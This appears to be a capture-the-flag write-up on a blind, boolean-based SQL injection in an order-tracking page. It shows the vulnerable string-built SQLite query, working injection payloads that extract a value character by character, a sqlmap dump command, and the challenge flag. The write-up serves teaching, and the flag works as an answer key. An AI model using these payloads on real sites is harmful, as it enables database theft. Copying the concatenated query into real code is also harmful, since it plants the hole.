# Order Tracker: Writeup (Web, Medium)

**Flag:** `flag{bl1nd_but_1_st1ll_r34d_y0ur_db}`
**Bug class:** Boolean-based blind SQL injection (SQLite)
**Skills:** spotting injection, building a true/false oracle, scripting character-by-character extraction (or driving sqlmap)

## The vulnerability

`/track` concatenates the `ref` parameter into its query and never echoes any
queried data - it only reports whether a row was found:

```python
query = "SELECT id FROM orders WHERE reference = '%s'" % ref
row = con.execute(query).fetchone()
result = "found" if row else "notfound"
```

- found  -> "Your order is on its way."
- not found -> "No order matches that reference."

That single bit is a perfect **boolean oracle**. Nothing is echoed, so this is
*blind*: the flag can't be dumped directly, only inferred.

## Finding it

- `ref=NW-5A91C2` -> on its way. `ref=NOPE` -> no match.
- `ref=zzz' OR 1=1-- -` -> on its way (always true).
- `ref=zzz' OR 1=2-- -` -> no match (always false).

So an injected boolean controls the response. (A broken payload like `zzz'`
returns "no match" with no SQL error text - errors are swallowed, keeping it
properly blind.)

## Extracting the flag

The flag is in `app_config` where `key='recovery_flag'`. Build conditions and
read the response:

- **Confirm the table** (blind, via `sqlite_master`):
  `zzz' OR (SELECT count(*) FROM sqlite_master WHERE name LIKE '%config%')>0-- -`
- **Length** of the value, by binary search:
  `zzz' OR (SELECT length(val) FROM app_config WHERE key='recovery_flag')>32-- -`
- **Each character**, by binary search on its codepoint:
  `zzz' OR (SELECT unicode(substr(val,1,1)) FROM app_config WHERE key='recovery_flag')>102-- -`

Binary search keeps it to ~7 requests per character. The reference solver does
exactly this:

```
python3 solve.py http://HOST:PORT
```

**With sqlmap** (the common tool, also fine):
```
sqlmap -u 'http://HOST:PORT/track?ref=NW-5A91C2' -p ref \
       --technique=B --string="on its way" --dump -T app_config
```
